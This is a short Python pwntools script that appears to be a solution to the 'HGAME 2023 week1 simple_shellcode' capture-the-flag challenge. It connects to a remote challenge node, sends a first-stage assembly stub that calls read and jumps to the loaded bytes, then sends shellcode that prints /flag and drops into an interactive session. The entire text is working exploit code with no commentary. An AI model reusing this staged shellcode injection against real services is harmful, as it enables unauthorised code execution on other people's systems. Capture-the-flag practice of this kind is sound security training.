from pwn import *
context(os = 'linux', arch = 'amd64', log_level = 'debug')
p = remote("node5.anna.nssctf.cn", 28033)
elf = ELF(r"E:\ctf\pwn\[HGAME 2023 week1]simple_shellcode\vuln")
libc = ELF(r"E:\ctf\pwn\[HGAME 2023 week1]simple_shellcode\libc-2.31.so")
payload = asm('''
    mov rdi, rax;
    mov rsi, rdx;
    add rsi, 0x10;
    syscall;
    call rsi;
''')
p.sendline(payload)
payload = asm(shellcraft.cat('/flag'))
p.sendline(payload)
p.interactive()